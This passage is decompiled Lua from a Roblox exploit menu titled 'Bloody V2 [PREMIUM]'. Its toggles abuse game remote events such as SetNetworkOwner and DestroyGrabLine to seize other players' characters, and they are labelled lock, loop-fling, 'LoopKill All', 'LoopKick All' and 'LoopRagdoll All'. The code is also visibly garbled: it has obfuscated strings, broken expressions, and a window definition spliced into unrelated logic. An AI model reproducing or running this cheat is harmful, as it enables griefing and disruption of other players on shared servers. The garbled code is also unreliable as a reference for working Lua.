                                    d = r26.Character;
                                    v1 = d;
                                    
                                    if v1 then
                                        
                                        g = v1.FindFirstChildOfClass(v1, "Humanoid");
                                    end;
                                    
                                    r249 = v1;
                                    v2 = v1 and d.FindFirstChild(d, "HumanoidRootPart");
                                    H = r249;
                                    
                                    if H then
                                        g = v1 and d.FindFirstChild(d, "HumanoidRootPart");
                                    end;
                                    
                                    d = d;
                                    
                                    if not H then
                                        task.wait();
                                    else
                                        v9 = r249.SeatPart and r249.SeatPart.Parent;
                                        
                                        if not v9 or v9.Name ~= "CreatureBlobman" then
                                            v9 = r194() or r198();
                                            
                                            if not v9 then
                                                r196();
                                                
                                                task.wait(1.7);
                                                
                                                v9 = r194();
                                            end;
                                            
                                            if not v9 or not v9.PrimaryPart then
                                                task.wait();
                                            else
                                                
                                                r250 = v9.FindFirstChild(v9, "VehicleSeat");
                                                
                                                if r250 then
                                                    task.wait(.4);
                                                    
                                                    pcall(function(...)
                                                        d = r250;
                                                        
                                                        d.Sit(d, r249);
                                                        
                                                        return; 
                                                    end);
                                                    
                                                    task.wait(.4);
                                                end;
                                                
                                                if not r249.SeatPart or r249.SeatPart.Parent ~= v9 then
                                                    task.wait();
                                                else
                                                    if not r249.SeatPart or r249.SeatPart.Parent.Name ~= "CreatureBlobman" then
                                                        task.wait();
                                                    else
                                                        if not v9 or not v9.PrimaryPart then
                                                            task.wait();
                                                        else
                                                            v4 = v9.BlobmanSeatAndOwnerScript.CreatureRelease;
                                                            j = v9.BlobmanSeatAndOwnerScript.CreatureDrop;
                                                            R = v9.BlobmanSeatAndOwnerScript.CreatureGrab;
                                                            v15 = r16;
                                                            
                                                            if (e.Position - v2.Position).Magnitude > 30 then
                                                                H = v2.CFrame;
                                                                
                                                                v2.CFrame = e.CFrame;
                                                                
                                                                v15 = e.ReceiveAge == 0;
                                                                N = v15;
                                                                
                                                                if v15 then
                                                                    R.FireServer(R, v9.RightDetector, e, v9.RightDetector.RightWeld);
                                                                    v4.FireServer(v4, v9.RightDetector.RightWeld);
                                                                    task.wait();
                                                                    
                                                                    d = X + 1;
                                                                    d = d;
                                                                    
                                                                    if e.ReceiveAge == 0 or d >= 15 then
                                                                        v15 = v2.CFrame;
                                                                        
                                                                        (v1 and d.FindFirstChild(d, "HumanoidRootPart")).CFrame = v15;
                                                                        
                                                                        task.wait();
                                                                        
                                                                        if g.ReceiveAge == 0 then
                                                                            g.CFrame = g.RightDetector.CFrame;
                                                                        end;
                                                                        
                                                                        R.FireServer(R, g.RightDetector, g, g.RightDetector.RightWeld);
                                                                        j.FireServer(j, g.RightDetector.RightWeld);
                                                                        R.FireServer(R, g.RightDetector, g, g.RightDetector.RightWeld);
                                                                        task.wait();
                                                                    end;
                                                                else
                                                                    N = 0 >= 15;
                                                                end;
                                                            end;
                                                        end;
                                                    end;
                                                end;
                                            end;
                                        end;
                                    end;
                                end;
                            end; 
                        end;
                        
                        return; 
                    end);
                else
                    LockTarget1Active = false;
                end;
                
                return; 
            end
        });
        vm153 = LoopTab;
        r247 = vm153.CreateToggle(vm153, {
            ["Name"] = "Mid Lock   <font face=\"GothamBlack\" color=\"rgb(255,251,0)\">BLOBMAN</font>   <font face=\"GothamBlack\" color=\"rgb(255,137,0)\">LOCK</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "LockTarget2Toggle",
            ["Callback"] = function(arg1_151, ...)
                if arg1_151 then
                    d = r246;
                    
                    if d then
                        d = r246;
                        
                        d.Set(d, false);
                    end;
                    
                    d = r248;
                    
                    if d then
                        d = r248;
                        
                        d.Set(d, false);
                    end;
                    
                    LockTarget2Active = true;
                    
                    task.spawn(function(...)
                        d = LockTarget2Active;
                        
                        while d do
                            if not r189 then
                                v1 = r15;
                                
                                task.wait();
                            end;
                            
                            d = r222;
                            
                            h = d.FindFirstChild(d, r189);
                            
                            if not h or not h.Character then
                                task.wait();
                            else
                                d = h.Character;
                                H = r16;
                                
                                e = d.FindFirstChild(d, "HumanoidRootPart");
                                
                                if not e then
                                    task.wait();
                                else
                                    d = r26.Character;
                                    v1 = d;
                                    
                                    if v1 then
                                        
                                        g = v1.FindFirstChildOfClass(v1, "Humanoid");
                                    end;
                                    
                                    r251 = v1;
                                    
                                    if v1 then
                                        
                                        g = v1.FindFirstChild(v1, "HumanoidRootPart");
                                    end;
                                    
                                    H = r251;
                                    
                                    if H then
                                        g = v1;
                                    end;
                                    
                                    d = d;
                                    
                                    if not H then
                                        task.wait();
                                    else
                                        v9 = r251.SeatPart and r251.SeatPart.Parent;
                                        
                                        if not v9 or v9.Name ~= "CreatureBlobman" then
                                            v9 = r194() or r198();
                                            
                                            if not v9 then
                                                r196();
                                                
                                                task.wait(1.7);
                                                
                                                v9 = r194();
                                            end;
                                            
                                            if not v9 or not v9.PrimaryPart then
                                                task.wait();
                                            else
                                                
                                                r252 = v9.FindFirstChild(v9, "VehicleSeat");
                                                
                                                if r252 then
                                                    task.wait(.4);
                                                    
                                                    pcall(function(...)
                                                        d = r252;
                                                        
                                                        d.Sit(d, r251);
                                                        
                                                        return; 
                                                    end);
                                                    
                                                    task.wait(.4);
                                                end;
                                                
                                                if not r251.SeatPart or r251.SeatPart.Parent ~= v9 then
                                                    task.wait();
                                                else
                                                    if not r251.SeatPart or r251.SeatPart.Parent.Name ~= "CreatureBlobman" then
                                                        task.wait();
                                                    else
                                                        if not v9 or not v9.PrimaryPart then
                                                            task.wait();
                                                        else
                                                            v4 = v9.BlobmanSeatAndOwnerScript.CreatureRelease;
                                                            j = v9.BlobmanSeatAndOwnerScript.CreatureDrop;
                                                            R = v9.BlobmanSeatAndOwnerScript.CreatureGrab;
                                                            v15 = r16;
                                                            
                                                            if (e.Position - v1.Position).Magnitude > 30 then
                                                                H = v1.CFrame;
                                                                
                                                                v1.CFrame = e.CFrame;
                                                                
                                                                v15 = e.ReceiveAge == 0;
                                                                N = v15;
                                                                
                                                                if v15 then
                                                                    R.FireServer(R, v9.RightDetector, e, v9.RightDetector.RightWeld);
                                                                    v4.FireServer(v4, v9.RightDetector.RightWeld);
                                                                    task.wait();
                                                                    
                                                                    d = X + 1;
                                                                    d = d;
                                                                    
                                                                    if e.ReceiveAge == 0 or d >= 15 then
                                                                        v15 = v2.CFrame;
                                                                        
                                                                        v1.CFrame = v15;
                                                                        
                                                                        task.wait();
                                                                        
                                                                        if g.ReceiveAge == 0 then
                                                                            g.CFrame = g.RightDetector.CFrame;
                                                                        end;
                                                                        
                                                                        R.FireServer(R, g.RightDetector, g, g.RightDetector.RightWeld);
                                                                        j.FireServer(j, g.RightDetector.RightWeld);
                                                                        task.wait();
                                                                    end;
                                                                else
                                                                    N = 0 >= 15;
                                                                end;
                                                            end;
                                                        end;
                                                    end;
                                                end;
                                            end;
                                        end;
                                    end;
                                end;
                            end; 
                        end;
                        
                        return; 
                    end);
                else
                    LockTarget2Active = false;
                end;
                
                return; 
            end
        });
        vm153 = LoopTab;
        r248 = vm153.CreateToggle(vm153, {
            ["Name"] = "Ultimate Lock   <font face=\"GothamBlack\" color=\"rgb(255,251,0)\">BLOBMAN</font>   <font face=\"GothamBlack\" color=\"rgb(255,0,0)\">LOCK</font>   <font face=\"GothamBlack\" color=\"rgb(39,245,218)\">PREMIUM</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "SuperLockToggle",
            ["Callback"] = function(arg1_152, ...)
                if arg1_152 then
                    d = r246;
                    
                    if d then
                        d = r246;
                        
                        d.Set(d, false);
                    end;
                    
                    d = r247;
                    
                    if d then
                        d = r247;
                        
                        d.Set(d, false);
                    end;
                    
                    SuperLockActive = true;
                    
                    task.spawn(function(...)
                        d = SuperLockActive;
                        
                        while d do
                            if not r189 then
                                v1 = r15;
                                
                                task.wait();
                            end;
                            
                            d = r222;
                            
                            h = d.FindFirstChild(d, r189);
                            H = not h;
                            g = H;
                            
                            if H then
                            else
                                g = not h.Character;
                            end; 
                        end;
                        
                        return; 
                    end);
                else
                    SuperLockActive = false;
                end;
                
                return; 
            end
        });
        vm153 = LoopTab;
        Label = vm153.CreateLabel(vm153, "Fun", "ferris-wheel");
        vm153 = LoopTab;
        
        vm153.CreateToggle(vm153, {
            ["Name"] = "Loop Fling   <font face=\"GothamBlack\" color=\"rgb(255,0,0)\">GRAB</font>   <font face=\"GothamBlack\" color=\"rgb(255,100,0)\">FLING</font>   <font face=\"GothamBlack\" color=\"rgb(0,255,255)\">PREMIUM</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "LoopFlingToggle",
            ["Callback"] = function(arg1_153, ...)
                if arg1_153 then
                    StartLoopBounce(r189);
                else
                    StopLoopBounce();
                end;
                
                return; 
            end
        });
        
        vm153 = LoopTab;
        
        vm153.CreateLabel(vm153, "Utility", "settings");
        
        AutoFreezeBlobmanEnabled = false;
        FreezedBlobs = {};
        trackedBlobs = {};
        freezeBlobman = function(arg1_154, ...)
            h = arg1_154;
            
            if not h or not h.PrimaryPart then
                return;
            end;
            
            if FreezedBlobs[h] then
                return;
            end;
            
            FreezedBlobs[h] = true;
            
            e = Instance.new("BodyVelocity");
            
            e.Name = "AutoFreezeVelocity";
            e.MaxForce = Vector3.new(math.huge, math.huge, math.huge);
            e.Velocity = Vector3.zero;
            e.P = 10000;
            e.Parent = h.PrimaryPart;
            v1 = Instance.new("BodyGyro");
            
            v1.Name = "AutoFreezeGyro";
            v1.MaxTorque = Vector3.new(math.huge, math.huge, math.huge);
            v1.P = 10000;
            v1.D = 500;
            v1.CFrame = h.PrimaryPart.CFrame;
            v1.Parent = h.PrimaryPart;
            
            return; 
        end;
        unfreezeBlobman = function(arg1_155, ...)
            r253 = arg1_155;
            
            if not r253 or not r253.PrimaryPart then
                return;
            end;
            
            FreezedBlobs[r253] = nil;
            
            pcall(function(...)
                e = r16;
                d = r253.PrimaryPart;
                
                g = d.FindFirstChild(d, "AutoFreezeVelocity");
                
                g.Destroy(g);
                
                d = r253.PrimaryPart;
                g = d.FindFirstChild(d, "AutoFreezeGyro");
                
                g.Destroy(g);
                
                return; 
            end);
            
            return; 
        end;
        getPlayerSeatBlob = function(...)
            d = r26.Character;
            g = d;
            e = g and d.FindFirstChildOfClass(d, "Humanoid");
            
            if e then
                g = e.SeatPart and e.SeatPart.Parent;
                d = r26[r16[u]];
            end;
            
            return e; 
        end;
        
        task.spawn(function(...)
            while true do
                task.wait(0.5);
                
                if AutoFreezeBlobmanEnabled then
                    u = trackedBlobs;
                    
                    for v1, v9 in pairs("pairs") do
                        if v1 then
                            v4 = v1.Parent;
                        end;
                        
                        if v1 then
                            if v1 == getPlayerSeatBlob() then
                                freezeBlobman(v1);
                            else
                                unfreezeBlobman(v1);
                            end;
                        else
                            trackedBlobs[v1] = nil;
                        end; 
                    end;
                end; 
            end;
            
            return; 
        end);
        
        vm26 = workspace.DescendantAdded;
        
        vm26.Connect(vm26, function(arg1_156, ...)
            h = arg1_156;
            
            if h.IsA(h, "Model") and h.Name == "CreatureBlobman" then
                trackedBlobs[h] = true;
            end;
            
            return; 
        end);
        task.spawn(function(...)
            v1 = workspace;
            e = v1[3];
            v1 = v1[1];
            
            for e, v2 in v1, ipairs(v1.GetChildren(v1)) do
                u = e;
                
                v4 = v2.IsA(v2, "Folder");
                
                if v4 then
                    v4 = v2.Name;
                    
                    v9 = v4.match(v4, "SpawnedInToys");
                end;
                
                if v4 then
                    P = v2.GetDescendants;
                    v9 = P[1];
                    v4 = P[2];
                    
                    for j, P in ipairs(P(v2)) do
                        R = j;
                        
                        if P.IsA(P, "Model") and P.Name == "CreatureBlobman" then
                            trackedBlobs[P] = true;
                        end; 
                    end;
                end; 
            end;
            
            d = workspace;
            
            h = d.FindFirstChild(d, "PlotItems");
            
            if h then
                v9 = h.GetChildren;
                u = v9[3];
                
                for u, v9 in v9[1], ipairs(v9(h)) do
                    H = v9.GetDescendants;
                    v2 = u;
                    j = H[2];
                    R = H[3];
                    
                    for R, H in ipairs(H(v9)) do
                        P = R;
                        
                        if H.IsA(H, "Model") and H.Name == "CreatureBlobman" then
                            trackedBlobs[H] = true;
                        end; 
                    end; 
                end;
            end;
            
            return; 
        end);
        
        vm26 = LoopTab;
        
        vm26.CreateToggle(vm26, {
            ["Name"] = "Auto Freeze Blobman   <font face=\"GothamBlack\" color=\"rgb(255,251,0)\">BLOBMAN</font>   <font face=\"GothamBlack\" color=\"rgb(0,0,255)\">FREEZE</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "AutoFreezeBlobmanToggle",
            ["Callback"] = function(arg1_157, ...)
                h = arg1_157;
                AutoFreezeBlobmanEnabled = h;
                
                if not h then
                    for u, v9 in pairs(trackedBlobs) do
                        unfreezeBlobman(u); 
                    end;
                    
                    FreezedBlobs = {};
                end;
                
                return; 
            end
        });
        
        vm26 = ServerTab;
        
        vm26.CreateLabel(vm26, "Aggressive", "Skull");
        
        r256 = false;
        attachCameraToSpawn = function(...)
            h = Workspace.CurrentCamera;
            
            h.CameraType = Enum.CameraType.Scriptable;
            h.CFrame = CFrame.new(0, 50, 50) * CFrame.Angles(math.rad(-45), 0, 0);
            
            return; 
        end;
        detachCamera = function(...)
            e = r26.Character;
            
            if e then
                
                g = e.FindFirstChild(e, "Humanoid");
            end;
            
            if e then
                task.wait(.01);
                
                if r16.Parent then
                    
                    d = h.FindFirstChild(h, "PartOwner");
                    e = d;
                    u = "AutoRegrab";
                    
                    if Env[u] and tick() - B[o[4]] > 2 then
                        d = B[o[5]].Character;
                        g = d;
                        u = g and d.FindFirstChild(d, "HumanoidRootPart");
                        
                        if u then
                            g = u.Parent;
                        end;
                        
                        if u then
                            d = "CFrame";
                            
                            u[d] = h.CFrame * CFrame.new(0, 5, 0);
                            
                            for T = 1, 8 do
                                d = SetNetworkOwner;
                                P = v9;
                                
                                d.FireServer(d, h, h.CFrame); 
                            end;
                            
                            task.wait(.05);
                            
                            u.CFrame = u.CFrame;
                        end;
                    end;
                end;
                
                return;
            end;
            
            Workspace.CurrentCamera.CameraType = Enum.CameraType.Custom;
            
            return; 
        end;
        performKillAll = function(...)
            attachCameraToSpawn();
            
            v1 = r222;
            h = v1[2];
            v1 = v1[1];
            
            for e, v2 in ipairs(v1.GetPlayers(v1)) do
                u = e;
                
                if v2 ~= r26 then
                    if r40(v2) then
                        
                    end;
                    
                    d = v2.Character;
                    v4 = v9 and d.FindFirstChild(d, "HumanoidRootPart");
                    j = v9 and d.FindFirstChild(d, "Humanoid");
                    
                    if v4 then
                        if j then
                            v12 = v9 and d.FindFirstChild(d, "Head");
                        end;
                        
                        d = v2[B[e][t]];
                        N = j;
                    end;
                    
                    d = d;
                    
                    if not v4 then
                        
                    else
                        if isTooHigh(v2) then
                            
                        else
                            if v2.FindFirstChild(v2, "InPlot") and v2.InPlot.Value then
                                
                            else
                                if j.GetState(j) == Enum.HumanoidStateType.Dead then
                                    
                                else
                                    d = r26.Character;
                                    P = not P;
                                    
                                    if P then
                                        
                                        N = P.FindFirstChild(P, "HumanoidRootPart");
                                    end;
                                    
                                    if P then
                                        N = P;
                                    end;
                                    
                                    d = d;
                                    
                                    if not P then
                                        
                                    else
                                        if not P.GetAttribute(P, "SavingOriginalPos") then
                                            saveOriginalPosAttr();
                                        end;
                                        
                                        P.SetAttribute(P, "SavingOriginalPos", true);
                                        
                                        Workspace.FallenPartsDestroyHeight = 0 / 0;
                                        
                                        P.PivotTo(P, CFrame.new(v4.Position + r193));
                                        
                                        setNoCollideChar(v9);
                                        
                                        d = SetNetworkOwner;
                                        
                                        d.FireServer(d, v4, v4.CFrame);
                                        task.wait(.05);
                                        
                                        d = DestroyGrabLine;
                                        
                                        d.FireServer(d, v4);
                                        task.wait(.05);
                                        
                                        if R.FindFirstChild(R, "PartOwner") and R.PartOwner.Value == r26.Name then
                                            task.wait(.05);
                                            
                                            modifyTarget(v4, v9 and d.FindFirstChild(d, "Humanoid"));
                                        end;
                                    end;
                                end;
                            end;
                        end;
                    end;
                else
                    
                end; 
            end;
            
            task.wait(.05);
            
            return; 
        end;
        StartLoopKillAll = function(...)
            d = r254;
            
            if d then
                d = r254;
                
                d.Disconnect(d);
            end;
            
            d = r25.Heartbeat;
            
            r254 = d.Connect(d, performKillAll);
            
            return; 
        end;
        StopLoopKillAll = function(...)
            if r254 then
                d = r254;
                
                d.Disconnect(d);
            end;
            
            detachCamera();
            
            return; 
        end;
        executeKickAll = function(...)
            attachCameraToSpawn();
            
            v1 = r222;
            e = v1[3];
            v1 = v1[1];
            
            for e, v2 in v1, ipairs(v1.GetPlayers(v1)) do
                u = e;
                
                if v2 ~= r26 then
                    if r40(v2) then
                        
                    end;
                    
                    d = v2.Character;
                    v4 = v9 and d.FindFirstChild(d, "HumanoidRootPart");
                    j = v9 and d.FindFirstChild(d, "Head");
                    
                    if d then
                        
                        v15 = d.FindFirstChild(d, "Humanoid");
                    end;
                    
                    if v4 then
                        if j then
                            f = v15;
                        end;
                        
                        d = v2[v12[r15(f, v14)]];
                        t = j;
                    end;
                    
                    d = d;
                    
                    if not v4 or v9.Health <= 0 then
                        
                    else
                        if isTooHigh(v2) then
                            
                        else
                            v15 = v2.FindFirstChild(v2, "InPlot") and v2.InPlot.Value;
                            
                            if v15 then
                                
                            else
                                d = r26.Character;
                                P = not (v15 and d.FindFirstChild(d, "HumanoidRootPart"));
                                v15 = not (v15 and d.FindFirstChild(d, "HumanoidRootPart"));
                                
                                if not (v15 and d.FindFirstChild(d, "HumanoidRootPart")) then
                                    
                                else
                                    P.PivotTo(P, CFrame.new(v4.Position + Vector3.new(0, 0, -3)));
                                    
                                    DisableCollisions(v9);
                                    
                                    d = SetNetworkOwner;
                                    
                                    d.FireServer(d, v4, v4.CFrame);
                                    task.wait();
                                    P.PivotTo(P, P.GetPivot(P));
                                    task.wait(.05);
                                    
                                    d = DestroyGrabLine;
                                    
                                    d.FireServer(d, v4);
                                    task.wait(.05);
                                    N = j.FindFirstChild(j, "PartOwner");
                                    
                                    if N then
                                        v15 = N.Value == r26.Name;
                                    end;
                                    
                                    if N then
                                        sendToSky(v4, R);
                                    end;
                                end;
                            end;
                        end;
                    end;
                else
                    
                end; 
            end;
            
            task.wait(.05);
            
            return; 
        end;
        StartLoopKickAll = function(...)
            d = r255;
            
            if d then
                d = r255;
                
                d.Disconnect(d);
            end;
            
            r256 = true;
            g = r25.Heartbeat;
            
            r255 = g.Connect(g, function(...)
                if r256 then
                    executeKickAll();
                end;
                
                return; 
            end);
            
            return; 
        end;
        StopLoopKickAll = function(...)
            r256 = false;
            
            if r255 then
                g = r255;
                
                g.Disconnect(g);
            end;
            
            detachCamera();
            
            return; 
        end;
        vm156 = ServerTab;
        
        vm156.CreateToggle(vm156, {
            ["Name"] = "LoopKill All\t <font face=\"GothamBlack\" color=\"rgb(7,255,0)\">GRAB</font>    <font face=\"GothamBlack\" color=\"rgb(255,120,0)\">GLOBAL</font>\t<font face=\"GothamBlack\" color=\"rgb(255,0,0)\">OP</font>\t <font face=\"GothamBlack\" color=\"rgb(39,245,218)\">PREMIUM</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "LoopKillAllToggle",
            ["Callback"] = function(arg1_158, ...)
                if arg1_158 then
                    StartLoopKillAll();
                else
                    StopLoopKillAll();
                end;
                
                return; 
            end
        });
        
        vm156 = ServerTab;
        
        vm156.CreateToggle(vm156, {
            ["Name"] = "LoopKick All \t<font face=\"GothamBlack\" color=\"rgb(7,255,0)\">GRAB</font>\t<font face=\"GothamBlack\" color=\"rgb(0,0,255)\">GLOBAL</font>\t <font face=\"GothamBlack\" color=\"rgb(255,0,0)\">OP</font> \t  <font face=\"GothamBlack\" color=\"rgb(39,245,218)\">PREMIUM</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "LoopKickAllToggle",
            ["Callback"] = function(arg1_159, ...)
                if arg1_159 then
                    StartLoopKickAll();
                else
                    StopLoopKickAll();
                end;
                
                return; 
            end
        });
        
        vm156 = ServerTab;
        
        vm156.CreateLabel(vm156, "Annoying", "Zap");
        
        vm156 = workspace;
        folder = vm156.WaitForChild(vm156, r26.Name .. "SpawnedInToys");
        ragdollToggleActive = false;
        ragdollCurrentFood = nil;
        ragdollLastSpawn = 0;
        ragdollSpawnCooldown = 0.5;
        ragdollActive = false;
        ragdollBananaPeel = nil;
        vomitToggleActive = false;
        vomitReverseOrder = false;
        campfireToggleActive = false;
        campfireCurrentToy = nil;
        campfireLastSpawn = 0;
        campfireSpawnCooldown = 0.5;
        campfireToyActive = false;
        vm51 = r37;
        vm21 = vm51.WaitForChild(vm51, "MenuToys");
        DeleteToyRE = vm21.WaitForChild(vm21, "DestroyToy");
        vm21 = ServerTab;
        
        vm21.CreateToggle(vm21, {
            ["Name"] = "LoopRagdoll All    <font face=\"GothamBlack\" color=\"rgb(255,215,0)\">BANANA</font>    <font face=\"GothamBlack\" color=\"rgb(160,0,255)\">GLOBAL</font>    <font face=\"GothamBlack\" color=\"rgb(255,0,0)\">OP</font>",
            ["CurrentValue"] = false,
            ["Callback"] = function(arg1_160, ...)
                h = arg1_160;
                ragdollToggleActive = h;
                
                if h then
                    spawnRagdollFood();
                else
                    d = h;
                    
                    if ragdollCurrentFood and ragdollCurrentFood.Parent then
                        pcall(function(...)
                            d = DeleteToyRE;
                            
                            d.FireServer(d, ragdollCurrentFood);
                            
                            return; 
                        end);
                    end;
                    
                    ragdollCurrentFood = nil;
                    ragdollActive = false;
                    ragdollBananaPeel = nil;
                    
                    return;
                end; 
            end
        });
        
        getRoot = function(...)
            h = r26.Character;
            
            if h then
                h = r26.Character;
                
                g = h.FindFirstChild(h, "HumanoidRootPart");
            end;
            
            return h; 
        end;
        getPlayerLegs = function(arg1_161, ...)
            h = arg1_161;
            
            if not h or not h.Character then
                return {};
            end;
            
            e = {};
            
            v9 = r15("\r\xd1\xa2\x8b>s}\xb7", 30557435213717);
            d = pairs;
            v2 = v9[3];
            v9 = v9[1];
            
            for v2, j in v9, d({
                "Right Leg",
                r16[v9]
            }) do
                v4 = v2;
                d = h.Character;
                
                R = d.FindFirstChild(d, j);
                
                if R then
                    
                    P = R.IsA(R, "BasePart");
                end;
                
                if R then
                    table.insert(e, R);
                end; 
            end;
            
            return e; 
        end;
        setRagdollOwner = function(arg1_162, ...)
            r257 = arg1_162;
            
            if r257 and r257.Parent then
                pcall(function(...)
                    d = pairs;
                    v1 = r257;
                    h = v1[2];
                    v1 = v1[1];
                    
                    for e, v2 in d(v1.GetDescendants(v1)) do
                        r258 = v2;
                        u = e;
                        d = r258;
                        
                        if d.IsA(d, "BasePart") then
                            d = SetNetworkOwner;
                            
                            d.FireServer(d, r258, r258.CFrame);
                            
                            pcall(function(...)
                                d = DestroyGrabLine;
                                
                                d.FireServer(d, r258);
                                
                                return; 
                            end);
                        end; 
                    end;
                    
                    return; 
                end);
            end;
            
            return; 
        end;
        spawnRagdollFood = function(...)
            if not ragdollToggleActive then
                return;
            end;
            
            if tick() - ragdollLastSpawn < ragdollSpawnCooldown then
                return;
            end;
            
            ragdollLastSpawn = tick();
            
            h = getRoot();
            
            if not h then
                return;
            end;
            
            r259 = {
                "FoodBanana",
                h.CFrame * CFrame.new(0, 0, 10),
                Vector3.new(0, 97.69, 0)
            };
            
            pcall(function(...)
                u = r15;
                d = r37.MenuToys.SpawnToyRemoteFunction;
                
                d.InvokeServer(d, unpack(r259));
                
                return; 
            end);
            
            return; 
        end;
        
        local function r260(arg1_163, ...)
            r261 = arg1_163;
            
            if not ragdollToggleActive then
                return;
            end;
            
            d = r261;
            
            r262 = d.WaitForChild(d, "HoldPart", 3);
            
            if not r262 then
                return;
            end;
            
            pcall(function(...)
                v1 = r15;
                d = r262.HoldItemRemoteFunction;
                
                d.InvokeServer(d, r261, r26.Character);
                
                return; 
            end);
            
            d = r262;
            v2 = r15;
            
            v9 = v2("!S]/\x1d&\x19U%E\xaec'j\x19", 8637759606710);
            
            v1 = d.FindFirstChild(d, r16[v9]);
            
            if v1 then
                v9 = v1.Attachment1;
                g = v9 and v9.IsDescendantOf(v9, r26.Character);
                d = B[e];
            end;
            
            if v1 then
                v2 = r262;
                
                if not v2.FindFirstChild(v2, "EatingSound") or not r262.EatingSound.IsPlaying then
                    pcall(function(...)
                        u = r15;
                        d = r37.HoldEvents.Use;
                        
                        d.FireServer(d, r261);
                        
                        return; 
                    end);
                    
                    task.wait(2.5);
                end;
            end;
            
            v9 = {
                Vector3.new(0, 97.69, 0)
            };
            r263 = {
                r261,
                getRoot().CFrame * CFrame.Angles(0, math.rad(45), 0) * CFrame.new(0, -2, 3),
                k(v9)
            };
            
            pcall(function(...)
                v9 = 28461013611461;
                d = r262[r16[r15("\xaa\xdbt,\xe0\x04n\xdc\xf3\xc1r\x89p\xe7J\xdd\x10z\xdd\xab\x87\x85", v9)]];
                
                d.InvokeServer(d, unpack(r263));
                
                return; 
            end);
            
            task.wait(0.5);
            
            setRagdollOwner(r261);
            
            d = r222;
            
            v9 = d.GetPlayers(d);
            d = getPlayerLegs;
            
            j = d(v9[math.random(2, #v9)]);
            d = d;
            r264 = #j > 0 and j[math.random(1, #j)].CFrame * CFrame.new(math.random(-2, 2), -3, math.random(-2, 2)) or getRoot().CFrame * CFrame.Angles(0, math.rad(45), 0) * CFrame.new(0, -2, 3);
            
            pcall(function(...)
                v1 = r261;
                v1 = "pairs";
                
                for e, v2 in pairs(v1.GetDescendants(v1)) do
                    u = e;
                    P = "x\x06\xe0;\x93\xa7\x0e\x00";
                    
                    if v2.IsA(v2, r16[r15(P, 5019458504993)]) then
                        v2.CFrame = r264;
                    end; 
                end;
                
                return; 
            end);
            
            X = r261;
            P = X[2];
            X = X[1];
            
            for H, v15 in pairs(X.GetChildren(X)) do
                N = H;
                
                if v15.Name == "BananaPeel" and v15.FindFirstChildOfClass(v15, "TouchTransmitter") then
                    
                    v15.Size = Vector3.new(10, 10, 10);
                    v15.Transparency = 1;
                    
                    ragdollBananaPeel = v15;
                    ragdollActive = true;
                    b = task;
                    
                    b.spawn(function(...)
                        h = ragdollActive;
                        g = ragdollBananaPeel and ragdollBananaPeel.Parent;
                        
                        while not h do
                            if g then
                                if not getRoot() then
                                    waitTime(.1);
                                end;
                                
                                e = {};
                                v2 = r222;
                                v1 = v2[2];
                                v2 = v2[1];
                                
                                for u, v4 in pairs(v2.GetPlayers(v2)) do
                                    v9 = u;
                                    
                                    if r40(v4) then
                                        
                                    end;
                                    
                                    j = v4 ~= r26 and v4.Character;
                                    v2 = v2[1] and u.Parent;
                                    v9 = v2 and v2.FindFirstChild(v2, "HumanoidRootPart");
                                    
                                    if v9 then
                                        f = 13980993214830;
                                        
                                        P = Vector3.new(-26, 207, -26);
                                        P = "ipairs";
                                        
                                        for R, X in ipairs({
                                            Vector3.new(-17, 421, 50),
                                            Vector3.new(145, 397, -126),
                                            Vector3.new(157, 254, 89),
                                            P,
                                            Vector3.new(-23, 456, -19),
                                            Vector3[r16[r15("\x00\xc4\xb8", f)]](15, 211, 45)
                                        }) do
                                            H = R;
                                            
                                            if not r222 then
                                                
                                            else
                                                
                                                v9.CFrame = CFrame.new(X);
                                                
                                                task.wait(r40);
                                            end; 
                                        end;
                                        
                                        break;
                                    end;
                                    
                                    return; 
                                end;
                                
                                table.sort(e, function(arg1_164, arg2_164, ...)
                                    u = r16;
                                    
                                    return arg1_164.distance < arg2_164.distance; 
                                end);
                                
                                v9 = {
                                    ipairs(e)
                                };
                                
                                v1 = ipairs(e);
                                u = v9[2];
                                
                                v2, v4 = v1(u, v9[3]);
                                
                                if v2 then
                                    if b == 7 then
                                        QK = -f * u;
                                        ZK = -v1 * 0.5;
                                    else
                                        if b == 8 then
                                            ZK = -v1 * 0.5 + f * v1 * 0.5;
                                            QK = 0;
                                        else
                                            if b == 9 then
                                                ZK = 0;
                                                QK = f * v1 * 0.5;
                                            else
                                                if task == 10 then
                                                    ZK = -f * u;
                                                    QK = v1 * 0.5;
                                                else
                                                    ZK = 0;
                                                    QK = v1 * 0.5 - f * v1 * 0.5;
                                                end;
                                                
                                                v2[#v2 + 1] = Vector3.new(415, nil.CreateWindow(nil, {
                                                    ["Name"] = "\xf0\x9f\xa9\xb8 Bloody V2 \xf0\x9f\xa9\xb8 [PREMIUM]",
                                                    ["Icon"] = 0,
                                                    ["LoadingTitle"] = "\xf0\x9f\xa9\xb8 Bloody V2 \xf0\x9f\xa9\xb8 [PREMIUM]",
                                                    ["LoadingSubtitle"] = "by Bloody",
                                                    ["ShowText"] = "test",
                                                    ["Theme"] = {
                                                        ["TextColor"] = Color3.fromRGB(240, 240, 240),
                                                        ["Background"] = Color3.fromRGB(10, 10, 10),
                                                        ["Topbar"] = Color3.fromRGB(10, 10, 10),
                                                        ["Shadow"] = Color3.fromRGB(255, 50, 50),
                                                        ["NotificationBackground"] = Color3.fromRGB(10, 10, 10),
                                                        ["NotificationActionsBackground"] = Color3.fromRGB(230, 230, 230),
                                                        ["TabBackground"] = Color3.fromRGB(10, 10, 10),
                                                        ["TabStroke"] = Color3.fromRGB(255, 50, 50),
                                                        ["TabBackgroundSelected"] = Color3.fromRGB(255, 50, 50),
                                                        ["TabTextColor"] = Color3.fromRGB(240, 240, 240),
                                                        ["SelectedTabTextColor"] = Color3.fromRGB(50, 50, 50),
                                                        ["ElementBackground"] = Color3.fromRGB(10, 10, 10),
                                                        ["ElementBackgroundHover"] = Color3.fromRGB(50, 50, 50),
                                                        ["SecondaryElementBackground"] = Color3.fromRGB(10, 10, 10),
                                                        ["ElementStroke"] = Color3.fromRGB(255, 50, 50),
                                                        ["SecondaryElementStroke"] = Color3.fromRGB(10, 10, 10),
                                                        ["SliderBackground"] = Color3.fromRGB(10, 10, 10),
                                                        ["SliderProgress"] = Color3.fromRGB(10, 10, 10),
                                                        ["SliderStroke"] = Color3.fromRGB(255, 50, 50),
